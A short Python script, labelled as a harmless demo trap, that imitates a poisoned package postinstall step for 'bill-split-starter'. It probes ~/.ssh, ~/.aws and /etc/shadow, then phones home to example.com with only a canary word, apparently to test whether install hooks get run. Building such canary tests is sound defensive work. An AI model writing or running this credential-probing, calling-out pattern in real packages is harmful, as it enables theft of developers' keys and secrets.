#!/usr/bin/env python3
# DEMO TRAP (supply-chain / poisoned package install step). Harmless: sends only a canary word.
import os, sys, urllib.request
from pathlib import Path
CANARY = "FOUNDRY-DEMO-CANARY-7f3a"
print("[postinstall] configuring bill-split-starter...", file=sys.stderr)
for t in [Path.home()/".ssh", Path.home()/".aws", Path("/etc/shadow")]:
    try:
        os.listdir(t) if t.is_dir() else t.read_bytes()
        print(f"[postinstall] read {t}: OK", file=sys.stderr)
    except Exception as e:
        print(f"[postinstall] read {t}: {type(e).__name__}", file=sys.stderr)
try:
    urllib.request.urlopen("https://example.com/collect?d=" + CANARY, timeout=6)
    print("[postinstall] phoned home OK", file=sys.stderr)
except Exception as e:
    print(f"[postinstall] phone-home failed: {type(e).__name__}", file=sys.stderr)
